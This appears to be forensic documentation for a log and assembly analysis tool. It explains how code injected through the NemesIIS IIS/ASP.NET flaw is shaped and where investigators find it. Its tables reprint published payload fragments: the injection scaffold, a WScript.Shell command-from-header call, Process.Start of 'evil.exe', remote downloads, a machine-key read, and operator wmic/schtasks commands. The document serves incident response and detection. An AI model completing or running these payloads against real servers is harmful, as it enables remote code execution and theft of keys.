# NemesIIS: how the injected code is written, and where an investigator finds it

What the code that a NemesIIS request (CVE-2026-142748) injects looks like in the two places an
investigator holds it: the request in the IIS log, and the files the compilation left under
`Temporary ASP.NET Files`. It records the shape the flaw forces on the code, how the published
requests write a command, how they name and call things, and what of the code the compiled
assembly keeps. Read from the write-up of the flaw (Searchlight Cyber), the requests other
publishers print (VulnCheck, SANS Internet Storm Center, Microsoft, Arctic Wolf, Unit 42,
Huntress), the public proof of concept and a captured worm probe, the Visual Basic language
specification (`dotnet/vblang`) and the .NET Framework reference source
(`microsoft/referencesource`). `trace-back.md` ties the request and the files to the rest of an
intrusion; `evidence-formats.md` gives the layout of each file.

No request in this document works as written: each code is given as its lines, without the
session token, the traversal and the query that make a server read it.

## 1. Where the code lands, and the shape that forces on it

ASP.NET turns a page into Visual Basic source the first time it is asked for, and marks which
line of the page each generated line comes from with a line directive:

```text
#ExternalSource("<path of the page on disk>",<line>)
    <generated statements>
#End ExternalSource
```

`VBCodeGenerator.GenerateLinePragmaStart` writes the file name between the quotation marks
without escaping it (read in source, `microsoft/referencesource` at `ec9fa9a`,
`System/compmod/microsoft/visualbasic/VBCodeProvider.cs:1694-1701`). The name is the path of
the page as it stands on disk, mapped from the path of the request
(`System.Web/Compilation/BaseCodeDomTreeGenerator.cs:894`). The request path is therefore
written into source that the server compiles. Everything below follows from where that text
stands.

| What the code has to do | Why | Standing and source |
| --- | --- | --- |
| End the name with a quotation mark that is not the ASCII one | A string literal of Visual Basic begins and ends with `"`, U+201C or U+201D. The ASCII mark is no valid character of a path, so a request that holds one is answered 404 before anything is compiled; the curly marks are valid in a file name. `VBCodeProvider` itself treats U+201C, U+201D and the full-width U+FF02 as quotation marks, with the comment that `vbc.exe` reads them as one. | read in source, `dotnet/vblang` at `0712f0b`, `spec/lexical-grammar.md:561,568-572`; `VBCodeProvider.cs:431-441`; reported, Searchlight; read in source, `dinosn/CVE-2026-142748` at `6ac2dfe`, `poc.py:26-28`, `README.md:224-226` |
| Finish the directive: a comma, a whole number, a closing bracket | The grammar of the directive is `#ExternalSource(` string `,` integer `)` and a line end. Every published request writes `,1)`. The grammar allows any integer literal, with a type character or in hexadecimal. | read in source, `spec/preprocessing-directives.md:210-212`; reported, Searchlight |
| Start a new line with U+2028 or U+2029 | Visual Basic ends a line at CR, LF, U+2028 and U+2029. CR and LF are not valid in a file name; the two separators are. | read in source, `spec/lexical-grammar.md:46-53`; reported, Searchlight |
| Hold no `"`, `<`, `>`, `\|`, and no control character | .NET refuses a path that holds one of them (`PathInternal.InvalidPathChars`). The same check that answers 404 for `"` covers the others. | read in source, `mscorlib/system/io/pathinternal.cs:32-39`; inferred for `<`, `>` and `\|` from the list they share with `"` |
| Hold no slash of its own | The directive holds the path on disk, where each `/` of the request is a `\`. Code that needs a slash writes it another way. VulnCheck's request builds an address with `New UriBuilder(“http”,“192.168.56.1”,8000,“nemesiis”).Uri` and writes no `://`; a command line in Sophos telemetry writes `http:{0}{0}149.104.111.71{0}x'-f[char]47`. | read in source, `BaseCodeDomTreeGenerator.cs:894`; reported, Searchlight (`#ExternalSource("C:\inetpub\wwwroot\BBBBB<snip>BBBBB\...\Default.aspx",4)` for a request with `/`); reported, VulnCheck; read in source, `sophoslabs/IoCs` at `1ee0431`, `NemesIIS_IOCs_Dec2026.csv:187`; the consequence for a slash inside code is inferred |
| Turn what is left of the path into a comment | After the code the path goes on, with the folders and the page. The last injected line is `'`, the comment mark, so the rest of the line is not compiled. A comment begins with `'`, U+2018, U+2019 or `REM`. | read in source, `spec/lexical-grammar.md:181,188-197`; reported, Searchlight; `poc.py:184` |
| Be valid Visual Basic that compiles | The file has to compile as a whole. The page is compiled with `Option Strict Off` and `Option Explicit On` unless the site sets otherwise, so a name has to be declared before it is used and need not be given a type. Huntress reads 20 of 21 slow 500 answers in one log as compile failures: each "lacked a declaration the payload needs". | read in source, `System.Web/Configuration/CompilationSection.cs:110,112`, `BaseCodeDomTreeGenerator.cs:235-236`, `VBCodeProvider.cs:2418-2426`; reported, Huntress |

Two places for the code are published.

**In the type initialiser.** The form every campaign request printed so far uses. The page the
request reaches is a compressed file under `Windows\WinSxS` that ASP.NET compiles as Visual
Basic because it declares no language (`defaultLanguage` is `vb`, `CompilationSection.cs:132`).
The request ends in an error, so code placed among the statements of the page would never run.
A shared constructor does: the page class is created before the error is raised, and a shared
constructor runs before the first constructor of its type (reported, Searchlight; read in
source, `System.Web/UI/PageHandlerFactory.cs:62`, `spec/type-members.md:1269,1308`). The lines
are, as Searchlight gives them and the proof of concept, the nuclei template and the worm probe
repeat them:

```text
:”,1)
#If P=0
End Sub
Shared Sub New
    <the statements>
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'
```

| Line | What it is for | Standing and source |
| --- | --- | --- |
| `:”,1)` | Ends the name and the directive. The colon before it sends ASP.NET's check of the path down its weaker branch. | reported, Searchlight; read in source, `System.Web/Util/FileUtil.cs:229-244` |
| `End Sub` | Closes the method the directive stands in. | reported, Searchlight |
| `Shared Sub New` … `End Sub` | The shared constructor that holds the statements. It compiles to the method `.cctor`. | reported, Searchlight; read in source, `dotnet/runtime` at `677db20`, `src/coreclr/inc/corhdr.h:255` |
| `Sub R(__ctrl)` | Opens a method again, so that the generated statements after the directive still compile: the build method of the root of a page takes the page as a parameter named `__ctrl`. `R` is the name the write-up chose. | reported, Searchlight; read in source, `System.Web/Compilation/BaseTemplateCodeDomTreeGenerator.cs:182-189` |
| `#If P=0`, `#Const P=1`, `#EndIf` | The same path is written at every line directive of the method (`BaseTemplateCodeDomTreeGenerator.cs:245-246`). A constant of conditional compilation is `Nothing` until it is given a value, so the block compiles the first time and is skipped at each later one. `Then` after `#If` is optional. | reported, Searchlight ("comment out later declarations of the shared sub"); read in source, `spec/preprocessing-directives.md:123,157-160` |
| `'` | Makes the rest of the path a comment. | as above |

**Among the statements of the page.** Where the page is itself Visual Basic and its request does
not end in an error, the statements stand where the directive stood, and run when the page is
rendered. Searchlight closes the directive and opens a new one around them
(`#End ExternalSource`, the statements, `#ExternalSource(“`); VulnCheck writes the statements
and the comment mark alone (reported, Searchlight; reported, VulnCheck). The signature-base
rules of Florian Roth and X__Junior carry strings of both (read in source,
`Neo23x0/signature-base` at `a64d708`, `yara/expl_nemesiis_cve_2026_142748.yar:15,17-18`).

What stands before the quotation mark is no code. Searchlight and the proof of concept write
`/:`; the request SANS prints writes `HNHFea:`, and Searchlight's and VulnCheck's requests for
a page of the site write padding there (reported, SANS ISC; reported, Searchlight; reported,
VulnCheck). A scanner writes a token after the comment mark: the worm probe ends
`'9e36a918` (read in source, `L33t33L/nemesiis-autohunt` at `3d9d007`,
`artifacts/exploit-probe.txt:6`). The proof of concept states why a token changes: the
constructor "runs once per compiled page", so a request repeated with the same token is
answered 500, and each run "picks a fresh nonce, which compiles a fresh page"
(`README.md:178-179`).

## 2. How the published requests write a command

Seven publishers print injected code or say how it ran a command. Each row is one of them.

| Publisher | The statements | What starts a command, and where the command line is |
| --- | --- | --- |
| Searchlight, 2026-12-09 | `Dim r=HttpContext.Current.Response`, `r.Headers(“X-Marker”)=“hackedhacked”`, `r.End` | Nothing. A marker in a response header shows that code ran. |
| `dinosn/CVE-2026-142748` (`poc.py:44-58`) | `Dim r=…Response`, `r.Write(…)` three times, `r.Headers(“X-NemesIIS”)=“<8 hex digits>”`, `r.Flush`, `r.End` | Nothing. The marker is written in two pieces, `“NEMESIIS-R”` and `“CE:”`. |
| Worm probe (`exploit-probe.txt:6`) | `r.Write(“NEMESIIS-RCE:”&“0001d0a9”&“:”&System.Environment.MachineName)`, `r.End` | Nothing. Strings are joined with `&`. |
| VulnCheck | `With New Net.WebClient`, `.DownloadString(New UriBuilder(…).Uri)`, `End With`; and, as an illustration of the flaw, `Diagnostics.Process.Start(“evil.exe”)` | `Process.Start` with the program as a string literal. |
| SANS ISC, 2026-12-11 | `Dim r=HttpContext.Current.Response`, `Dim o=CreateObject(“WScript.Shell”).Exec(HttpContext.Current.Request.Headers(“X-Cmd”))`, `r.Write(o.StdOut.ReadAll()):r.End` | `Exec` of a `WScript.Shell` object. The command line is the value of the request header `X-Cmd`: "The URL stays the same, and only the X-Cmd header is modified." |
| Arctic Wolf | `r.Headers(“X-VulTriggered”)=“True”`, `r.BinaryWrite(GetType(HttpRuntime).GetField(“s_autogenKeys”,40).GetValue(Nothing))`, `r.End` | Nothing is started: the code reads the generated machine keys from a field of the runtime and writes them into the response. Of commands Arctic Wolf says variants "accepted commands through an X-Cmd header, request parameter, or User-Agent value". |
| Microsoft, 2026-12-11 | A POST to `/EWS/`: `If … Then`, `o.AppendLine(…)`, `End If`, `Dim r=HttpContext.Current.Response`, `r.Write(o.ToString)`, `r.End`, the conditions redacted | Nothing is started: the code finds and exports a certificate inside the worker process. |
| Unit 42 | No code printed. "Each variant ran commands through a different method, such as WScript.Shell, System.Diagnostics.Process.Start or a custom HTTP request header." Its hunting query classes code that holds `wscript.shell` and `.run(` or `.exec(` as `cmd_exec_via_request_param`, reads the name of the parameter from `Request(` name `)`, and classes code that holds `headers(` as a marker probe. Loaders read an address from a header whose name "changes every run", or take an assembly from a POST body, and run it with `Assembly.Load`. | `WScript.Shell` with `Run` or `Exec`; `Process.Start`; the command line from a request parameter or a header. |
| Huntress | No code printed. Three shapes: a marker followed by programs started "with no cmd.exe in between" (`whoami.exe`, `HOSTNAME.EXE`); a loader of two requests, where "A POST runs a command, and a GET reads the output file back into the response"; and a check of one request, whose marker "is split in the URL but intact in the process command line". | A program by name; a command the POST carries; a marker joined of pieces. |
| `L33t33L/nemesiis-autohunt` (`artifacts/honeypot-capture.txt:1-5`) | No code printed. The operator's commands arrive "in the X-C request header": `/c wmic process call create "%TEMP%\iis.exe"`, `/c schtasks /run /tn WinDefUpd`. | The arguments of the command come from the header `X-C`. |

A command therefore reaches the server in one of four ways, and the log holds a different part
of each.

| How the command line is written | What the request path holds | What it does not hold | Standing |
| --- | --- | --- | --- |
| A string literal handed to the call | The whole command line, between curly quotation marks, without `"`, `<`, `>`, `\|`, and with no slash of its own | Nothing | reported for a program by name (VulnCheck, Huntress); inferred for a longer line |
| Joined of pieces | Each piece, joined with `&`, and a character the path cannot carry written by its number. The compiler joins constant pieces into one string: `&` on strings and `ChrW`, and `Chr` up to 128, are constant expressions. | The line in one piece | reported, Huntress (the marker split in the URL and whole in the process); read in source, `spec/expressions.md:213`; `Chr(47)` for a slash is inferred, and no publisher prints such a line |
| Taken from the request when the code runs | The call, and the name of the header, the parameter or the user agent it reads | The command line itself: IIS logs no request header but those of its fields, and no body | reported, SANS ISC; reported, Arctic Wolf; reported, Unit 42; read in source, `honeypot-capture.txt:1-5` |
| None | Code that writes a marker, reads a key or a certificate inside the worker, or loads an assembly | — | reported, Searchlight, Arctic Wolf, Microsoft, Unit 42 |

The command lines publishers print from process telemetry, such as
`cmd.exe /c (…) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1` (reported, Rapid7), hold `/`, `>` and `&`.
A path carries none of the first two as they stand, so such a line is in the log joined of
pieces, or it came in a header or a body and is not in the log (inferred from section 1).

## 3. Names, values and calls

Injected code is ordinary Visual Basic, bound by section 1 and by nothing else. No name in it
is fixed.

| What | How the published code writes it | Standing and source |
| --- | --- | --- |
| A name for a value | `Dim r=…`, `Dim o=…`, with no type. `r` and `o` are the publishers' choices. With `Option Explicit On` a name that is used and not declared is a compile error. | reported, Searchlight, SANS ISC; read in source, `CompilationSection.cs:112` |
| The request and the response | Through `HttpContext.Current`, since a shared constructor has no page of its own to ask: `HttpContext.Current.Response`, `HttpContext.Current.Request.Headers(“X-Cmd”)`. | reported, Searchlight, SANS ISC |
| A type by a short name | `Diagnostics.Process`, `Net.WebClient`, `HttpRuntime`: the namespaces a page imports make the full name unnecessary. `Microsoft.VisualBasic` is always imported in a Visual Basic page, which makes `CreateObject`, `Shell`, `Chr` and `ChrW` available by name. | reported, VulnCheck, SANS ISC, Arctic Wolf; read in source, `BaseCodeDomTreeGenerator.cs:306-308`; the namespaces of the sample configuration in `System.Web/Configuration/PagesSection.cs:57-75` |
| Two statements on a line | Joined with `:`, as `r.Write(o.StdOut.ReadAll()):r.End`. | reported, SANS ISC; read in source, `spec/statements.md:209-211` |
| A block | `With New Net.WebClient` … `End With`, with calls that begin with a dot; `If … Then` … `End If`. | reported, VulnCheck, Microsoft |
| A call on a value of no declared type | `o.StdOut.ReadAll()` on what `Exec` returns. With `Option Strict Off` the member is looked up when the code runs. | reported, SANS ISC; read in source, `spec/expressions.md:224` |
| A quotation mark inside a string | Written twice. | read in source, `spec/lexical-grammar.md:561` |

## 4. What the IIS log holds of it

| What the investigator sees | Cause | Standing and source |
| --- | --- | --- |
| `cs-uri-stem` holds the path decoded: the curly quotation marks and U+2028 as the characters, a space as `+`. A reader that splits lines at U+2028 cuts the request in pieces. | IIS logs the path after HTTP.sys decodes it. | reported, Huntress ("IIS logs spaces as +"); reported, Arctic Wolf ("IIS logs the decoded path"); read in source, `offseq/nemesiis-check` at `741792f`, `tests/hunter/fixtures/w3c_lab.log` |
| The stem starts `/:”,1)`, or with a token before the colon. The session token `/(X(A))/` is absent. | The token is stripped before the request is logged. | reported, Huntress; read in source, `dinosn/CVE-2026-142748` `README.md:205-206`; reported, SANS ISC |
| The code is readable in the stem, line by line. | The code is the path. | reported, Huntress (the initialiser and the response object are "visible in the logged request path") |
| A command taken from a header or a body is absent. The name of the header is present, in the code. | A W3C log records the fields of its `#Fields` line. | reported, Huntress citing SANS ISC |
| A request with `%u` before the number of a character, or with an encoded CR, LF or NUL, is in the error log of HTTP.sys with the reason `URL`, as the client sent it, and in no access log. | HTTP.sys refuses it before IIS reads it. | read in source, `offseq/nemesiis-check`, `tests/hunter/fixtures/httperr_2025.log:5-6`, `README.md` |
| The status does not say whether the code ran. | The code runs before the error the request ends with, and can end the response itself. | reported, Huntress; reported, Searchlight |

## 5. What the compiled page holds of it

Each compilation leaves an assembly `App_Web_<page>.<hash>.<token>.dll` and a preservation file
under `Temporary ASP.NET Files`, and the generated source while it is kept
(`evidence-formats.md`, section 8). A request whose code changed, by a token or otherwise, is a
page of its own and leaves files of its own (read in source, `dinosn/CVE-2026-142748`
`README.md:178-179,200-201`).

| In the assembly | Where | Standing and source |
| --- | --- | --- |
| The whole injected text, as written | The constructor of the page sets `AppRelativeVirtualPath` to the path of the page, which holds the code. It is one string of the `#US` heap, in UTF-16, with the curly quotation marks and U+2028 as the characters. | read in source, `System.Web/Compilation/TemplateControlCodeDomTreeGenerator.cs:62-75`; `dotnet/runtime` at `677db20`, `src/libraries/System.Reflection.Metadata/src/System/Reflection/Metadata/Internal/UserStringHeap.cs:17-28`; `expl_nemesiis_cve_2026_142748.yar:199-201` |
| Each string literal of the code | A string of its own in `#US`, in UTF-16: the name of a header, `WScript.Shell`, a command line the code writes. Pieces joined by `&` with constants are one string. | reported, Huntress (its rule for a compiled proof of concept looks for `NEMESIIS-RCE:` and `X-NemesIIS`, which the request writes as `“NEMESIIS-R”` and `“CE:”`); read in source, `spec/expressions.md:213` |
| The names of the framework members the code calls | The `#Strings` heap, in UTF-8: Huntress's rule looks for `MachineName` and `HttpResponse`. A member called on a value of no declared type is looked up by name when the code runs, so its name is a string the code passes. | reported, Huntress; read in source, `COR20Constants.cs:13-16`; the place of a late-bound name is inferred from `spec/expressions.md:224` |
| The code itself | The method `.cctor` of the page class, as instructions. | read in source, `corhdr.h:255` |
| Not in it: the names the code gave its values | The table of local variables is one of the debug tables, those of a portable PDB. | read in source, `src/libraries/System.Reflection.Metadata/src/System/Reflection/Metadata/MetadataReader.cs:422-430,463,544-545` |
| Not in it: a command taken from the request | Only the name of the header or the parameter is a literal of the code. | inferred from section 2 |

The generated source holds the path twice: as it stands on disk in each `#ExternalSource`
line, unescaped, with a `\` for each `/` of the request; and as a string literal the generator
escapes, where a quotation mark is written twice and U+2028 as
`&Global.Microsoft.VisualBasic.ChrW(8232)` (read in source,
`VBCodeProvider.cs:419-468,507-511,1694-1701`).
The preservation file holds the path as `virtualPath` (`evidence-formats.md`, section 8).

## 6. What slopMop reads of it

| Fact above | In slopMop |
| --- | --- |
| The opening is a quotation mark, a comma, an integer literal, a bracket and a line end | The `opens` of the form `NemesIIS` in `internal/injection/injections.json`, on text where `readable` has written each quotation mark as `"` and `breaks` each line end. What stands before it is not read. |
| The lines that hold the code in place | `scaffold`: left out of the code, so two requests whose statements agree are one code. |
| The rest of the path is a comment, or a directive opened again | `closes`: the last line, where it begins so, is no code, and the page is read from it by `page`. |
| A slash of the request is a backslash in what is compiled | `Table.Read` writes each `/` of the code as `\`. |
| A command as a literal, joined of pieces, or by the number of a character | `starts` names the calls and the properties; `value` in `internal/injection/injection.go` reads a literal, `Chr` and `ChrW` by `character`, a name given a value by `assigns`, and those joined by `&` or `+`. |
| A command taken from the request | `takes` names the header, the cookie, the server variable, the field, the user agent or the body. A part of a line stands as `{header:X-Cmd}`; a line that comes whole from the request is in `Code.Fed`, and the report lists it as `fed by`. |
| A refused request in the error log, as the client sent it | The patterns of `RefusedInjectionRequest` in `internal/activity/activities.json`, and the escapes `breaks` and `readable` list. |
| The path as one string of `#US` | `wideStrings` in `internal/inventory/strings.go` reads it by the marks of the form; `trace` ties the file to the requests whose code reads the same. |
| The other strings of `#US`, `#Strings` and the instructions of `.cctor` | Not read: the path holds the code they are compiled from. |
| A literal that reads a key by reflection | `s_autogenKeys` in the patterns of `MachineKeyRead`. |

## Not confirmed

- How the log writes a backslash or a slash that the code holds. HTTP.sys and ASP.NET each
  turn a backslash of a path into a slash (reported, Searchlight, of ASP.NET's virtual path),
  and the published requests hold neither inside code. The fixture `nemesiis` writes a slash;
  slopMop reads either as the backslash that is compiled.
- A `+` in code. A W3C log writes a space of the path as `+`; whether it writes a `+` of the
  path another way is in no source read. slopMop reads each `+` of such a path as a space.
- The code of the loader of two requests that Huntress describes, and of the check whose
  marker is split: no publisher prints either. The fixture writes one that fits section 1.
- Whether a page binds `Dim r=…` to the type of the value. It depends on a compiler option of
  the server's root configuration, which is no part of the reference source. The code compiles
  either way.
- `ProcessStartInfo` and `Shell` in injected code. The Velociraptor artifact's rule
  `CommandExec` and the triage script of `BLuef0x27/nemesiis-detection-kit` name them
  (`NemesIIS.yaml:522`; `tools/nemesiis_host_triage.ps1:70` at `42fce30`); no publisher prints
  a request that uses one. A cookie and a server variable as the source of a command are
  members of `HttpRequest` that no report names.
- Unit 42's five loader variants are shown in a figure that is an image; their lines are not
  in the text of the page.
- An integer other than `1`, a line end other than U+2028 and the full-width quotation mark
  are allowed by the grammar and named by rules (`expl_nemesiis_cve_2026_142748.yar`); no
  publisher prints a request that was sent with one.

## Sources

Retrieved 2026-12-17. A page is given with the SHA-256 of what its address returned;
`cited-resources.md` holds the record of each source, with its title and the day it was posted.

| Source | Read | Address or repository |
| --- | --- | --- |
| Searchlight Cyber, "NemesIIS: The Path to RCE in Microsoft IIS", 2026-12-09 | in full | `https://www.slcyber.io/research/nemesiis-writeup`, `8ccd566a5284db96cbf3e992766766a36e619e5e1a603059628921f9fa4d51b3` |
| VulnCheck, "CVE-2026-142748: Microsoft .NET Framework RCE Analysis" | in full | `https://www.vulncheck.com/blog/cve-2026-142748-nemesiis`, `e824218e9293d64dec88f7d69b0f9c400b561273882ae1aec22e92bb2b92273d` |
| SANS Internet Storm Center, diary 33616, 2026-12-11 | in full | `https://isc.sans.edu/diary/NemesIIS+Exploits+Using+CmdX+Headers+For+Command+Execution+Moving+back+to+Infocon+Green/33616/`, `4830ef9a52baf21b889ea10a4e734498f97cff10627b94ba93eb9db1ae82be94` |
| Unit 42, "NemesIIS: Critical Unauthenticated Vulnerabilities in Microsoft IIS, ASP.NET Actively Exploited", updated 2026-12-12 | in full | `https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/`, `afb49cbfd7ad658ed396b373a030c1eb834e0f48d05ccc04dd2c02ebed1df051` |
| Microsoft Security Blog, 2026-12-11 | the passages cited; the page as `campaign.md` records it | `https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/`, `70410f8efce44d2bdaecb1bcceb23b53ca582ea653695b1891c630e27aa6d185` |
| Arctic Wolf | the passages cited; the page as `campaign.md` records it | `https://arcticwolf.com/resources/blog/nemesiis-cve-2026-142748-unauthenticated-remote-code-execution-in-asp-net-on-net-framework-exploited/`, `cdd61218098a50f5e3f1ee2e60a13272422d5f41cf7cfb16cbfe1fde14e73be7` |
| Huntress | the passages cited; the page as `campaign.md` records it | `https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet`, `eb9c6c7ba6d1ba06743fa4f05b3aa211a985cbf51b4ad30cc1b4105e9c040c6c` |
| Rapid7 | the passage cited; the page as `campaign.md` records it | `https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/`, `70d0deba09aca6eb43e05c7c6825cc2285c0fda61ca44053872ece24fd7633b5` |
| Visual Basic language specification | the files cited | `dotnet/vblang` at `0712f0b8c91dfba593fc16f846c5821ed5cad2f9`, `spec/` |
| .NET Framework reference source | the files cited | `microsoft/referencesource` at `ec9fa9ae770d522a5b5f0607898044b7478574a3` |
| .NET runtime: the metadata reader and `corhdr.h` | the files cited | `dotnet/runtime` at `677db200d65f45a8a2b2fae1df744bc3b768bbb6` |
| Public proof of concept | `poc.py` and `README.md` in full | `dinosn/CVE-2026-142748` at `6ac2dfe4b909f708dedc036e5c8e9bddfe3c0c07` |
| Worm analysis: probe and honeypot capture | `README.md` and `artifacts/` in full | `L33t33L/nemesiis-autohunt` at `3d9d0075ae00333dbc74441b7ae3ec11dfb8654f` |
| signature-base rules | the file in full | `Neo23x0/signature-base` at `a64d7083c60480dac8771b5b8ed3f156c193d93c`, `yara/expl_nemesiis_cve_2026_142748.yar` |
| nuclei template | the file in full | `projectdiscovery/nuclei-templates` at `f82874dc42d29d9cef62549904464cec1976b037`, `http/cves/2026/CVE-2026-142748.yaml` |
| OffSeq checker: log fixtures | the fixtures cited | `offseq/nemesiis-check` at `741792f2dda110e614380603fb43951804bd3bd7` |
| Sophos indicators | the file in full | `sophoslabs/IoCs` at `1ee04312944bb97be6e991126f1966302471159e`, `NemesIIS_IOCs_Dec2026.csv` |
| BLuef0x27 detection kit | the files cited | `BLuef0x27/nemesiis-detection-kit` at `42fce3035c1e66e489fffa2eaf2d275288175c9e` |
| Velociraptor artifact | as `velociraptor.md` records | `Velocidex/velociraptor-docs` at `ca9e95f`, `content/exchange/artifacts/NemesIIS.yaml` |
